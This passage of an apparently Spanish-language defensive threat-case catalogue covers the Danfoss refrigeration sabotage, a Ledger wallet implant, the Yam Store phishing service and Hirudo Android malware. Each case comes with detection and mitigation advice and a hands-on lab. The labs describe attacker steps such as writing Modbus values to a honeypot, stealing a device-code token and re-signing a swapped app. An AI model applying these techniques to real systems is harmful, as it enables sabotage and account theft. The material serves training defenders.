                <li><a href="https://www.bleepingcomputer.com/news/security/ivanti-warns-of-connect-secure-zero-day-exploited-in-attacks/" target="_blank" rel="noopener">BleepingComputer — Ivanti warns of Connect Secure zero-day exploited in attacks</a></li>
                <li><a href="https://rapid7.com/blog/post/etr-additional-ivanti-connect-secure-zero-days-exploited-in-the-wild-cve-2026-111357-cve-2026-118527" target="_blank" rel="noopener">Rapid7 — Additional Ivanti Connect Secure zero-days exploited in the wild (CVE-2026-111357, CVE-2026-118527)</a></li>
                <li><a href="https://www.bleepingcomputer.com/news/security/ivanti-patches-two-more-connect-secure-zero-days-chained-in-attacks/" target="_blank" rel="noopener">BleepingComputer — Ivanti patches two more Connect Secure zero-days chained in attacks</a></li>
              </ul>
            </div>
          </div>
        </details>
        <details class="case" id="case-danfoss-supermercados" data-cat="apt" data-added="2026-10-14" data-year="2026">
          <summary>
            <span class="case-year mono">2026</span>
            <div class="case-head-main">
              <p class="case-name">Danfoss AK-SM/AK-SC — sabotaje de refrigeración en supermercados franceses</p>
              <p class="case-summary">Control remoto de neveras y congeladores vía controladores industriales expuestos, con descongelado forzado y alimentos destruidos.</p>
              <div class="case-tags">
                <span class="tag tag-cat">APT / Ciberarma</span>
                <span class="tag tag-attck">T0883</span>
                <span class="tag tag-attck">T0836</span>
                <span class="tag tag-attck">T0879</span>
              </div>
            </div>
            <span class="case-caret">›</span>
          </summary>
          <div class="case-body">
            <div class="field">
              <p class="field-label">Qué es</p>
              <p>Ataque contra controladores de refrigeración industrial Danfoss (series AK-SM y AK-SC) que gestionan la climatización de cámaras frigoríficas en cadenas de supermercados. La noche del 11 de octubre de 2026 los atacantes tomaron control remoto de las unidades, activaron el modo de descongelado y subieron la temperatura hasta 50°C en algunos casos, obligando a destruir el género. Afectó a cientos de tiendas de Intermarché, Netto, Coopérative U, Carrefour, Monoprix y E.Leclerc en Francia, con reportes sin confirmar de impacto también en España, Portugal, Polonia, Alemania y Bélgica. No hubo atribución pública en las primeras semanas. En noviembre de 2026 el centro de coordinación de crisis cibernéticas francés, el C4, atribuyó el sabotaje a la unidad Shahid Kaveh del IRGC iraní, también conocida como CyberAv3ngers (ver la ficha dedicada a esa atribución), y la noche del 1 al 2 de noviembre el mismo patrón se repitió en ocho países europeos con controladores de Danfoss, Copeland y Dixell (ver la ficha del sabotaje de refrigeración en Europa).</p>
            </div>
            <div class="field">
              <p class="field-label">Cómo funciona</p>
              <p>CERT-FR (ANSSI) confirmó "numerosos compromisos" en las series AK-SM 800/AK-SC 355, descatalogadas desde 2021 y 2016 respectivamente y sin parches disponibles, y también en algunas unidades AK-SM 800A actuales que corrían firmware desactualizado. El vector técnico exacto no está confirmado. Claroty había documentado en 2025 tres fallos en el AK-SM 800A, <code>CVE-2025-41450</code> (bypass de autenticación en versiones previas a la 4.2) y <code>CVE-2025-41451</code>/<code>CVE-2025-41452</code> (inyección de comandos y DoS que requieren login previo, corregidos en la 4.3.1), sin que exista vínculo oficial con este incidente. Claroty había contabilizado miles de interfaces de gestión del AK-SM 800A accesibles directamente desde internet, el mismo patrón de exposición que Danfoss ya había señalado en ataques previos contra supermercados en Rusia e Israel en 2022.</p>
            </div>
            <div class="field">
              <p class="field-label">Ejemplo real</p>
              <p>La fiscalía de París abrió investigación a través de su sección de cibercrimen junto con la Office anti-cybercriminalité (OFAC) de la policía francesa, que no debe confundirse con la OFAC del Tesoro de EEUU; un analista de Sekoia confirmó a Reuters afectación en otros países europeos sin dar detalles. Danfoss ya documentó en 2025 precedentes casi idénticos, 16 supermercados en Rusia y 40 en Israel en 2022, atribuyendo el de Israel a interfaces de gestión sin firewall ni VPN.</p>
            </div>
            <div class="field">
              <p class="field-label">Detección</p>
              <p>Hipótesis de caza — cualquier controlador AK-SM/AK-SC con su interfaz de gestión alcanzable directamente desde internet es ya el hallazgo en sí, antes de buscar explotación; escanear el rango IP propio contra el puerto de gestión de estos dispositivos (Shodan/Censys son el punto de partida obvio, ver fichas de herramientas). Fuentes de datos — logs de acceso remoto del propio controlador y del firewall perimetral, cambios de setpoint o de modo fuera de la ventana de mantenimiento programada, sesiones iniciadas desde IPs ajenas al proveedor de mantenimiento habitual. A fecha de hoy Danfoss y CERT-FR no han publicado IOCs.</p>
              <p>Hipótesis de caza adicional, inicios de sesión correctos en la interfaz web del controlador con credenciales por defecto o desde direcciones ajenas al mantenedor, seguidos de cambios masivos de setpoint o de modo de descongelado de madrugada, la franja en la que se lanzaron las dos oleadas. El historial de CyberAv3ngers contra HMI expuestas con contraseñas por defecto apunta en la misma dirección.</p>
            </div>
            <div class="field">
              <p class="field-label">Mitigación</p>
              <p>Desconectar de internet las interfaces de gestión de AK-SM/AK-SC o restringir el acceso remoto a IPs de confianza del proveedor de mantenimiento, recomendación explícita de CERT-FR. Ante sospecha de compromiso, su secuencia es limitar el acceso de red solo al proveedor, reset de fábrica, aplicar todos los parches disponibles, cambiar credenciales, revisar cuentas existentes y reconfigurar el dispositivo por completo. Los modelos AK-SM 800/AK-SC 355 no tienen parche, Danfoss recomienda sustituirlos; en el AK-SM 800A actualizar a la rama 4.x antes de saltar a la 5.3.x, porque no se puede hacer downgrade, y mantener activo el Strict Session Control (HTTPS obligatorio, por defecto desde la 4.0).</p>
            </div>
            <div class="field">
              <p class="field-label">Para practicar</p>
              <div class="lb-prac"><p><strong>Resumen.</strong> atacar desde K un honeypot industrial en L como lo haría un operador tipo CyberAv3ngers, buscar el equipo expuesto, entrar con credenciales por defecto y cambiar un valor de proceso simulado, y ver después en los logs del honeypot cada paso</p><p><strong>Qué hace el atacante.</strong> busca en internet controladores industriales con la interfaz de gestión expuesta, entra con credenciales por defecto o por un fallo sin parche y cambia consignas para romper la cadena de frío. No necesita malware, le basta con la propia interfaz. Deja escaneos, un inicio de sesión desde una IP ajena y escrituras de valores fuera de la ventana de mantenimiento</p><div class="lb-meta"><span class="lb-base">Laboratorio K y L</span><span>45 min</span><span>2 GB de RAM</span></div><p><strong>Cómo probarlo.</strong></p><ol><li><span>Busca en Shodan o Censys cuántos equipos de esa familia aparecen expuestos, sin conectarte a ninguno.</span></li><li><span>En L levanta <code>Conpot</code> en Docker, un honeypot industrial gratuito, con su plantilla por defecto.</span></li><li><span>Desde K escanea Conpot dentro de labnet con <code>nmap</code> e identifica los servicios industriales que expone.</span></li><li><span>Desde K escribe un valor en uno de sus registros Modbus con un cliente Modbus conocido, imitando el cambio de consigna.</span></li><li><span>En L revisa los logs de Conpot y localiza el escaneo, la conexión y la operación de escritura con la IP de K.</span></li><li><span>Escribe una lista de bastionado, quitar de internet, VPN, cambiar credenciales y sustituir equipos sin soporte.</span></li></ol><p class="lb-see"><strong>Qué deberías ver.</strong> en los logs de Conpot, el escaneo de K por protocolo y la operación de escritura Modbus desde la IP de K, el equivalente a un cambio de setpoint hecho desde fuera.</p><p><strong>Cómo limpiar.</strong> para Conpot y borra sus logs.</p><p class="lb-sub"><strong>Sin instalar nada.</strong> el aviso del CERT-FR y las búsquedas guardadas de Shodan sobre sistemas industriales.</p></div>
            </div>
            <div class="field">
              <p class="field-label">Fuentes</p>
              <ul class="sources">
                <li><a href="https://thehackernews.com/2026/10/attackers-heat-french-supermarket.html" target="_blank" rel="noopener">The Hacker News — Attackers Heat French Supermarket Fridges</a></li>
                <li><a href="https://www.bleepingcomputer.com/news/security/cyberattack-shuts-down-refrigerators-at-french-supermarkets/" target="_blank" rel="noopener">BleepingComputer — Cyberattack shuts down refrigerators at French supermarkets</a></li>
                <li><a href="https://www.cyber.gouv.fr/actualites/campagnes-de-d%C3%A9stabilisation-et-sabotage-men%C3%A9es-%C3%A0-lencontre-des-int%C3%A9r%C3%AAts-fran%C3%A7ais-par-la-r%C3%A9publique-islamique-diran/" target="_blank" rel="noopener">ANSSI — Campagnes de déstabilisation et sabotage menées à l’encontre des intérêts français par la République islamique d’Iran</a></li>
                <li><a href="https://therecord.media/france-blames-iran-for-fridge-cyberattacks" target="_blank" rel="noopener">The Record — France blames Iran for fridge cyberattacks</a></li>
              </ul>
            </div>
          </div>
        </details>
        <details class="case" id="case-ledger-cryptobilis" data-cat="supply" data-added="2026-10-14" data-year="2026">
          <summary>
            <span class="case-year mono">2026</span>
            <div class="case-head-main">
              <p class="case-name">Ledger — implante de hardware vía reseller CryptoBilis</p>
              <p class="case-summary">Un chip LTE añadido a wallets de hardware filtra la seed phrase por red celular, pasando la verificación de autenticidad de fábrica.</p>
              <div class="case-tags">
                <span class="tag tag-cat">Cadena de suministro</span>
                <span class="tag tag-attck">T1195.003</span>
                <span class="tag tag-attck">T1200</span>
              </div>
            </div>
            <span class="case-caret">›</span>
          </summary>
          <div class="case-body">
            <div class="field">
              <p class="field-label">Qué es</p>
              <p>Implante de hardware no autorizado encontrado en wallets de hardware Ledger vendidas a través del reseller del sudeste asiático CryptoBilis, usado para drenar criptomonedas de los usuarios afectados. Ledger confirmó la manipulación el 10 de octubre de 2026, un día después de abrir la investigación; según reportes de usuarios, los dispositivos manipulados llevaban circulando desde al menos el 16 de septiembre, vendidos a casi mitad de precio. Ledger no ha publicado modelo exacto, mecanismo ni cifras, los detalles técnicos vienen de investigadores externos (Mark Karpelès y Tibane Labs), no de la propia empresa.</p>
            </div>
            <div class="field">
              <p class="field-label">Cómo funciona</p>
              <p>El implante captura la salida de pantalla y las pulsaciones de los botones del dispositivo para reconstruir la seed phrase que el usuario ve al configurarlo, y la exfiltra por red celular mediante una <strong>eSIM</strong> y un módulo LTE blindado, sin pasar por el ordenador ni la red del usuario, así que ningún control de red lo detecta. Tibane Labs documentó dos variantes, una con una batería más pequeña que comparte alimentación con el implante (microcontrolador STM32G431KBU6 y eSIM de 2×2 mm con antena pegada sobre la batería), y otra más avanzada que corre sobre la batería original aprovechando el hueco bajo la pantalla OLED, con el cableado de antena oculto en el borde. En ambas, las marcas del microcontrolador y de la eSIM estaban raspadas para impedir identificar el componente, y la placa es una flex PCB "panelizada", fabricación en serie, no un montaje manual aislado. El Genuine Check de fábrica de Ledger no detecta el implante porque el <strong>Secure Element</strong> original permanece intacto; el chip añadido convive con el hardware legítimo en vez de sustituirlo.</p>
            </div>
            <div class="field">
              <p class="field-label">Ejemplo real</p>
              <p>Ledger vinculó todos los reportes de usuarios con fondos drenados de forma inesperada a dispositivos vendidos por CryptoBilis; estimaciones de prensa no confirmadas por Ledger sitúan las pérdidas entre 86 y 93 millones de dólares. Trezor, competidor directo, reaccionó revisando su propia red de resellers tras conocerse el caso, y a comienzos de noviembre de 2026 confirmó un implante parecido, una placa adicional con módulo celular entre la pantalla y la placa principal de un Trezor Safe 5 vendido por el mismo CryptoBilis (ver la ficha dedicada), lo que confirma que el problema es el reseller y no un fabricante concreto.</p>
            </div>
            <div class="field">
              <p class="field-label">Detección</p>
              <p>Hipótesis de caza — para cualquier wallet de hardware comprada fuera del canal oficial, inspección física antes del primer uso. Señales documentadas por los investigadores — batería más pequeña o reemplazada, cable de antena adicional cerca de la batería o del borde superior, componentes añadidos bajo la pantalla que no deberían estar ahí. Ninguna señal de red lo delata, porque la exfiltración va por LTE, no por la conexión del usuario.</p>
              <p>En una organización que entrega hardware sensible a sus empleados, el equivalente de caza es T1200, vigilar dispositivos nuevos conectados a equipos críticos. Fuentes de datos, Security 6416 con la auditoría de actividad PnP activada, el registro Microsoft-Windows-Kernel-PnP Configuration con los eventos 400 y 410, y las claves <code>USBSTOR</code> del registro.</p>
            </div>
            <div class="field">
              <p class="field-label">Mitigación</p>
              <p>Comprar hardware wallets solo en canales oficiales autorizados, Ledger ha pedido a sus resellers no reponer devoluciones. Si el dispositivo procede de CryptoBilis y aún no se ha configurado, no iniciar el setup; si ya se configuró, mover los fondos a un dispositivo nuevo con una seed phrase nueva, nunca reusar la seed que pudo haber visto el dispositivo comprometido.</p>
            </div>
            <div class="field">
              <p class="field-label">Para practicar</p>
              <div class="lb-prac"><p><strong>Resumen.</strong> añadir desde el hipervisor un dispositivo de hardware inesperado a W, como haría quien manipula un equipo en la cadena de suministro, y cazar después en W la huella que deja cada dispositivo nuevo</p><p><strong>Qué hace el atacante.</strong> un revendedor no oficial vendía carteras de hardware con un implante que capturaba la pantalla y los botones para reconstruir la frase semilla y la enviaba por una eSIM y un módulo móvil escondido. La víctima configuraba su cartera sin notar nada. En un equipo corporativo, el equivalente es un dispositivo añadido que el sistema reconoce sin que nadie lo pida, y eso sí deja huella</p><div class="lb-meta"><span class="lb-base">Laboratorio K y W</span><span>30 min</span><span>4 GB de RAM</span></div><p><strong>Cómo probarlo.</strong></p><ol><li><span>En W activa la auditoría de actividad PnP y toma una instantánea.</span></li><li><span>Como atacante, conecta a W desde el hipervisor un dispositivo USB virtual, por ejemplo un almacenamiento o un adaptador de red, sin avisar al usuario.</span></li><li><span>En W revisa el Security 6416 y el registro Kernel-PnP Configuration y localiza el dispositivo nuevo con su identificador de hardware.</span></li><li><span>Lee el aviso de Ledger y las fotos del implante y apunta qué diferencias físicas tenía el dispositivo manipulado.</span></li><li><span>Escribe una lista de comprobación para recibir hardware sensible, comprar al fabricante, revisar precintos, inspeccionar batería y antena y verificar la autenticidad.</span></li></ol><p class="lb-see"><strong>Qué deberías ver.</strong> en W, un Security 6416 y un evento 400 de Kernel-PnP con el identificador del dispositivo que acabas de conectar, y una lista de recepción de hardware lista para usar.</p><p><strong>Cómo limpiar.</strong> desconecta el dispositivo virtual y restaura la instantánea de W.</p><p class="lb-sub"><strong>Sin instalar nada.</strong> la documentación de Ledger sobre la comprobación de autenticidad y el aviso de Trezor sobre CryptoBilis.</p></div>
            </div>
            <div class="field">
              <p class="field-label">Fuentes</p>
              <ul class="sources">
                <li><a href="https://www.bleepingcomputer.com/news/security/ledger-confirms-hardware-wallet-spy-implant-behind-crypto-thefts/" target="_blank" rel="noopener">BleepingComputer — Ledger confirms hardware wallet spy implant behind crypto thefts</a></li>
                <li><a href="https://www.coindesk.com/tech/2026/10/12/ledger-says-unauthorized-implant-found-in-at-least-one-device-sold-by-cryptobilis" target="_blank" rel="noopener">CoinDesk — Ledger says unauthorized implant found in device sold by CryptoBilis</a></li>
                <li><a href="https://trezor.io/blog/news/implant-reported-in-a-trezor-sold-by-cryptobilis" target="_blank" rel="noopener">Trezor — Implant reported in a Trezor sold by CryptoBilis</a></li>
              </ul>
            </div>
          </div>
        </details>
        <details class="case" id="case-stormyamstore" data-cat="trust" data-added="2026-10-15" data-year="2026">
          <summary>
            <span class="case-year mono">2026</span>
            <div class="case-head-main">
              <p class="case-name">Storm-3119 / Yam Store — phishing-as-a-service a escala de M365</p>
              <p class="case-summary">Un marketplace que vende tenants de Microsoft 365 comprometidos y kits de phishing con panel en vivo facilitó más de mil millones de mensajes maliciosos antes de su disrupción.</p>
              <div class="case-tags">
                <span class="tag tag-cat">Cadena de confianza</span>
                <span class="tag tag-attck">T1566.002</span>
                <span class="tag tag-attck">T1528</span>
                <span class="tag tag-attck">T1098.003</span>
                <span class="tag tag-attck">T1586.003</span>
              </div>
            </div>
            <span class="case-caret">›</span>
          </summary>
          <div class="case-body">
            <div class="field">
              <p class="field-label">Qué es</p>
              <p>Marketplace de habla china que Microsoft rastrea como <strong>Storm-3119</strong>, también conocido como Yam Store, operando como <em>initial access broker</em> — vende acceso a tenants de Microsoft 365 y Google comprometidos o caducados, además de tres kits de phishing (CoGUI, Haozi, también llamado Phoenix, e Iron Man System) desarrollados por el grupo que Microsoft llama Storm-2990. Microsoft Threat Intelligence, su Digital Crimes Unit y la empresa Resecurity publicaron la investigación y anunciaron la disrupción de la infraestructura el 14 de octubre de 2026.</p>
            </div>
            <div class="field">
              <p class="field-label">Cómo funciona</p>
              <p>La cadena documentada por Microsoft tiene cinco etapas. Reconocimiento, una herramienta en Flask ejecutada de forma anónima sobre Tor localiza tenants de Microsoft 365 y evalúa su licenciamiento e información de Azure. Takeover, los operadores usan client secrets robados en flujos de autenticación <em>application-only</em> para resetear contraseñas sin alertar al usuario, asignar licencias educativas y conceder atributos privilegiados, con paneles de administración en PHP, Java/Spring y Cloudflare Workers. Abuso de almacenamiento, ya con una cuenta de Global Administrator comprometida, añaden un <strong>service principal</strong> de PnP Management Shell con permisos amplios de Microsoft Graph y usan el SharePoint y OneDrive del propio tenant como hosting masivo del contenido de phishing. Soporte de phishing y DNS, una plataforma propia gestiona dominios, certificados TLS y el enrutado a través de Cloudflare. Tienda, un storefront automatizado con nivel de sub-revendedor cobra en Alipay, WeChat Pay y USDT, con Telegram para los avisos de pedido. El kit insignia, Iron Man System, se vende por suscripción con más de 2335 plantillas en más de 139 países, usa WebSocket para que el operador vea en vivo lo que teclea la víctima y decida qué pantalla mostrarle a continuación, y envía a un bot de Telegram cada credencial, dato de tarjeta o código de verificación introducido. Entre las técnicas de evasión, geofencing, CAPTCHA falso para frenar el análisis automatizado, listas de IP permitidas y bloqueadas, y automatización que localiza organizaciones con nombre caducado para reutilizar sus datos legítimos y esquivar las detecciones existentes. Algunos actores que compran acceso a Storm-3119 abusan además del flujo de <strong>device code</strong> de Microsoft 365 para que la víctima autorice sin saberlo una aplicación legítima y entregue el token resultante al atacante.</p>
            </div>
            <div class="field">
              <p class="field-label">Ejemplo real</p>
              <p>Desde enero de 2026 la operación facilitó más de mil millones de correos y SMS de phishing contra más de 75 000 organizaciones en más de 139 países, con Estados Unidos y Japón entre los más afectados. Microsoft deshabilitó más de 20 000 tenants vinculados a Yam Store, que entre todos habían habilitado más de 140 000 dominios maliciosos.</p>
            </div>
            <div class="field">
              <p class="field-label">Detección</p>
              <p>Hipótesis de caza, buscar en los logs de Entra ID inicios de sesión de aplicación (<em>application-only</em>, sin usuario interactivo) que añaden un service principal nuevo con permisos de Graph sobre correo o archivos, sobre todo si el principal se llama algo genérico tipo PnP Management Shell y no corresponde a una integración conocida. Fuentes de datos, Entra ID sign-in logs y audit logs para altas de service principal y cambios de rol, logs de Exchange Online y SharePoint/OneDrive para picos de tráfico de descarga hacia fuera del tenant, y telemetría de autenticación para flujos de device code completados fuera del horario o la geografía habituales del usuario. Microsoft no publicó IOCs de red reproducibles en el post citado en Fuentes, hay que trabajar sobre el patrón de comportamiento, no sobre dominios o hashes concretos.</p>
              <p>Búsquedas concretas en Entra ID, en los audit logs las actividades de alta de service principal, de asignación de app roles a un service principal y de consentimiento a una aplicación hechas por una cuenta de Global Administrator fuera de un cambio aprobado, y en los sign-in logs el campo de protocolo de autenticación con valor de device code en usuarios que nunca lo usan.</p>
            </div>
            <div class="field">
              <p class="field-label">Mitigación</p>
              <p>Limitar cuanto sea posible el número de cuentas con rol de Global Administrator y exigirles MFA resistente a phishing (FIDO2/passkeys) vía Conditional Access. Revisar periódicamente los service principals con permisos de Graph sobre correo, archivos o directorio, y revocar los que no estén documentados. Tratar el flujo de device code como una superficie de ataque, restringirlo o monitorizarlo en Conditional Access en vez de dejarlo abierto por defecto. Resetear la contraseña de un usuario no revoca el acceso de una aplicación con su propio client secret, hay que revisar y revocar esas credenciales por separado.</p>
            </div>
            <div class="field">
              <p class="field-label">Para practicar</p>
              <div class="lb-prac"><p><strong>Resumen.</strong> abusar desde K del flujo de device code contra un proveedor de identidad de laboratorio en L, como hacen los compradores de acceso de Storm-3119 contra Microsoft 365, y cazar después en sus eventos el token entregado al atacante</p><p><strong>Qué hace el atacante.</strong> pide un código de dispositivo para una aplicación legítima, convence a la víctima de introducirlo en la página oficial de inicio de sesión y recoge el token resultante sin tocar su contraseña ni su MFA. Con acceso de administrador añade service principals con permisos amplios para quedarse. Deja una autorización de dispositivo que la víctima no inició y, después, altas de aplicaciones</p><div class="lb-meta"><span class="lb-base">Laboratorio K y L</span><span>45 min</span><span>4 GB de RAM</span></div><p><strong>Cómo probarlo.</strong></p><ol><li><span>En L levanta <code>Keycloak</code> en Docker con un realm de laboratorio, un usuario víctima y un cliente con el flujo de device authorization activado, y activa el registro de eventos.</span></li><li><span>Desde K, como atacante, solicita un código de dispositivo para ese cliente y guarda el código de usuario.</span></li><li><span>Haz de víctima e introduce ese código en la página de Keycloak con el usuario de laboratorio.</span></li><li><span>Desde K canjea el código por un token y comprueba que tienes sesión como la víctima.</span></li><li><span>En L revisa los eventos de Keycloak y localiza la autorización de dispositivo y la emisión del token, con la IP de K.</span></li><li><span>Completa con logs grabados de inicio de sesión de Entra ID con robo de token de <code>Security-Datasets</code> y escribe una regla de device code fuera de lo habitual.</span></li></ol><p class="lb-see"><strong>Qué deberías ver.</strong> en los eventos de Keycloak, la petición de código desde la IP de K, la aprobación de la víctima y la emisión del token a K, el mismo patrón que en Entra ID aparece como inicio de sesión con protocolo device code.</p><p><strong>Cómo limpiar.</strong> para y borra el contenedor de Keycloak y los datos descargados.</p><p class="lb-sub"><strong>Sin instalar nada.</strong> los retos de identidad en la nube de CyberDefenders.</p></div>
            </div>
            <div class="field">
              <p class="field-label">Fuentes</p>
              <ul class="sources">
                <li><a href="https://www.microsoft.com/en-us/security/blog/2026/10/14/the-hidden-network-inside-the-phishing-infrastructure-ecosystem-powering-global-cybercrime/" target="_blank" rel="noopener">Microsoft Security Blog — The hidden network: inside the phishing infrastructure ecosystem</a></li>
                <li><a href="https://www.bleepingcomputer.com/news/security/global-takedown-hits-network-behind-1-billion-phishing-messages/" target="_blank" rel="noopener">BleepingComputer — Global takedown hits network behind 1 billion phishing messages</a></li>
                <li><a href="https://www.darkreading.com/cyberattacks-data-breaches/yam-store-phishing-network-behind-billion-messages" target="_blank" rel="noopener">Dark Reading — Yam Store: The Phishing Network Behind a Billion Messages</a></li>
              </ul>
            </div>
          </div>
        </details>
        <details class="case" id="case-hirudo" data-cat="banking" data-added="2026-10-15" data-year="2026">
          <summary>
            <span class="case-year mono">2026</span>
            <div class="case-head-main">
              <p class="case-name">Hirudo — malware bancario Android que sustituye la app real por una copia troyanizada</p>
              <p class="case-summary">Instala una copia parcheada de la propia app del banco con un motor de hooking embebido, capaz de falsificar el certificado de firma y la verificación de integridad de Google.</p>
              <div class="case-tags">
                <span class="tag tag-cat">Malware bancario</span>
                <span class="tag tag-attck">T1655</span>
                <span class="tag tag-attck">T1417.002</span>
                <span class="tag tag-attck">T1513</span>
              </div>
            </div>
            <span class="case-caret">›</span>
          </summary>
          <div class="case-body">
            <div class="field">
              <p class="field-label">Qué es</p>
              <p>Familia de malware bancario para Android documentada por la firma de seguridad móvil ThreatFabric y publicada el 14 de octubre de 2026, centrada hasta ahora en bancos indonesios pero con muestras dirigidas también a entidades de China, India, México, Marruecos y Tailandia. Se distribuye disfrazada de apps de compras, contenido para adultos o drama shorts (nombres observados Shopora, 1V1 X, ZoyaTV, KoiShort) que funcionan de verdad como anuncian, pero actúan como loader.</p>
            </div>
            <div class="field">
              <p class="field-label">Cómo funciona</p>
              <p>Tras la instalación, el loader muestra una notificación de actualización falsa que pide permisos, incluido el servicio de <strong>Accessibility</strong>. Con ese permiso, Hirudo lanza el desinstalador de la app bancaria legítima, descarga una copia parcheada y usa Accessibility para instalarla, dos pasos en los que la víctima podría interrumpir el proceso si se fija. La copia conserva casi todo el código original de la app del banco, pero carga un motor de <strong>hooking</strong> construido sobre los frameworks de código abierto YAHFA y Dobby (ver ficha de herramienta en Herramientas), que corre dentro del propio proceso de la app bancaria. Con ese hooking, Hirudo sustituye el certificado de firma cuando la app lo consulta, oculta que el servicio de Accessibility está activo, retira la protección contra capturas de pantalla para poder grabar y ver la pantalla en remoto, y modifica los certificados de key attestation retransmitiendo las peticiones de Play Integrity a través de un servidor del propio operador. El keybox de atestación que usa ya se filtró públicamente y Google marcó dos de sus certificados como comprometidos, así que una comprobación de revocación del lado del servidor sí puede detectar la falsificación. Roba contraseñas bancarias, PIN de pago, secretos de desbloqueo del dispositivo y SMS, y además transmite pantalla, accede a ambas cámaras y recopila mensajes, capturas y audio, mostrando páginas de pago falsas que capturan el PIN y simulan un pago correcto.</p>
            </div>
            <div class="field">
              <p class="field-label">Ejemplo real</p>
              <p>ThreatFabric identificó ocho apps bancarias distintas troyanizadas en copias de Hirudo, suplantando al menos siete bancos indonesios. Encontraron además un panel de backend sin proteger con miles de entradas de credenciales de aplicación y datos de dispositivo, pantalla de bloqueo y perfil financiero, el número real de víctimas se desconoce porque el panel no distinguía pruebas de los operadores de infecciones reales.</p>
            </div>
            <div class="field">
              <p class="field-label">Detección</p>
              <p>Hipótesis de caza, para un banco, cualquier sesión que pase la comprobación de Play Integrity pero cuyo certificado de key attestation coincida con uno de los dos ya marcados como comprometidos por Google es una señal de falsificación, no de dispositivo legítimo. Fuentes de datos, en el lado del banco, logs de verificación de integridad y attestation del backend de la app, y telemetría de EDR móvil (MDM/MTD) buscando servicios de Accessibility activos que la propia app no declaró. En el lado del usuario, Play Protect y una comparación del hash de la app instalada contra la versión oficial de la tienda detectan la sustitución.</p>
              <p>Hipótesis de caza adicional, la secuencia desinstalación e instalación de la misma app bancaria en pocos minutos con un certificado de firma distinto. Android no permite actualizar una app con otra firma, por eso Hirudo necesita desinstalar primero la legítima, y esa secuencia es visible para un MTD o para el backend del banco si la app reporta la huella de su certificado real, no la que devuelve el hooking. El keybox de atestación filtrado (ver glosario) y los certificados ya revocados por Google son la otra pista fiable del lado del servidor.</p>
            </div>
            <div class="field">
              <p class="field-label">Mitigación</p>
              <p>Para bancos, validar la integridad y el attestation en el servidor, no solo en el cliente, atar esas comprobaciones a la sesión y a las acciones protegidas en concreto (login, transferencia), y mantener controles de riesgo transaccional y comportamiento además de la verificación de integridad puntual. Para usuarios, mantener el dispositivo actualizado, evitar APKs fuera de la tienda oficial y ejecutar análisis periódicos de Play Protect.</p>
            </div>
            <div class="field">
              <p class="field-label">Para practicar</p>
              <div class="lb-prac"><p><strong>Resumen.</strong> sustituir desde K una app de código abierto instalada en A por una copia firmada con otra clave, como hace Hirudo con la app del banco, y comprobar después qué huellas deja el cambio de firma y el permiso de Accesibilidad</p><p><strong>Qué hace el atacante.</strong> una app falsa pide el permiso de Accesibilidad con una actualización inventada, desinstala la app real del banco, instala una copia troyanizada y pulsa los botones por el usuario. La víctima sigue viendo su banco de siempre, pero es la copia del atacante. Deja una desinstalación seguida de una instalación del mismo paquete con otro certificado y un servicio de Accesibilidad activo</p><div class="lb-meta"><span class="lb-base">Laboratorio K y A</span><span>45 min</span><span>4 GB de RAM</span></div><p><strong>Cómo probarlo.</strong></p><ol><li><span>En A instala desde F-Droid una app de código abierto sencilla y anota con <code>adb</code> la huella de su certificado de firma.</span></li><li><span>En K descarga el APK de esa misma app y fírmalo de nuevo con una clave de laboratorio propia con <code>apksigner</code>, sin modificar su código.</span></li><li><span>Desde K intenta instalar la copia encima de la original y comprueba que Android lo rechaza; después desinstala la original e instala la copia, como hace Hirudo.</span></li><li><span>Compara en A la huella del certificado antes y después y revisa en <code>logcat</code> los eventos de paquete eliminado y añadido.</span></li><li><span>Concede el permiso de Accesibilidad a una app legítima de la tienda, mira con <code>adb</code> los servicios de accesibilidad activos y desactívalo después.</span></li></ol><p class="lb-see"><strong>Qué deberías ver.</strong> en A, la misma app con una huella de certificado distinta, el rechazo de la actualización con otra firma, la pareja de eventos de desinstalación e instalación en logcat y el servicio de accesibilidad mientras está activo.</p><p><strong>Cómo limpiar.</strong> desinstala la copia y la app de accesibilidad y restaura el emulador.</p><p class="lb-sub"><strong>Sin instalar nada.</strong> los informes de ThreatFabric y Cleafy sobre troyanos bancarios Android.</p></div>
            </div>
            <div class="field">
              <p class="field-label">Fuentes</p>
              <ul class="sources">
                <li><a href="https://www.threatfabric.com/blogs/hirudo-from-fake-updates-to-patched-banking-apps" target="_blank" rel="noopener">ThreatFabric — Hirudo: From Fake Updates to Patched Banking Apps</a></li>
                <li><a href="https://www.bleepingcomputer.com/news/security/hirudo-android-malware-replaces-banking-apps-to-evade-security-checks/" target="_blank" rel="noopener">BleepingComputer — Hirudo Android malware replaces banking apps to evade security checks</a></li>
              </ul>
            </div>
          </div>
        </details>
        <details class="case" id="case-motwzeroday" data-cat="trust" data-added="2026-10-15" data-year="2026">
          <summary>
            <span class="case-year mono">2026</span>
            <div class="case-head-main">
              <p class="case-name">CVE-2026-96951 — bypass de Mark of the Web explotado como zero-day</p>
              <p class="case-summary">Un fallo en el Windows Shell permite que un fichero descargado de internet se abra como si fuera local, desactivando de un golpe SmartScreen, la Vista protegida de Office y el resto de avisos que dependen de esa marca.</p>
              <div class="case-tags">
                <span class="tag tag-cat">Cadena de confianza</span>
                <span class="tag tag-attck">T1553.005</span>
                <span class="tag tag-attck">T1204.002</span>
                <span class="tag tag-attck">T1566.002</span>
              </div>
            </div>
            <span class="case-caret">›</span>
          </summary>
          <div class="case-body">
            <div class="field">
              <p class="field-label">Qué es</p>
              <p>Zero-day del Windows Shell parcheado el 13 de octubre de 2026 dentro del Patch Tuesday de ese mes (1413 CVEs corregidos en total según SecurityWeek, 1411 según el recuento de BleepingComputer, tres de ellos zero-days). Registrado como <code>CVE-2026-96951</code>, CVSS 3.1 de 8.8, es el único de los tres que Microsoft confirma explotado activamente antes del parche.</p>
            </div>
            <div class="field">
              <p class="field-label">Cómo funciona</p>
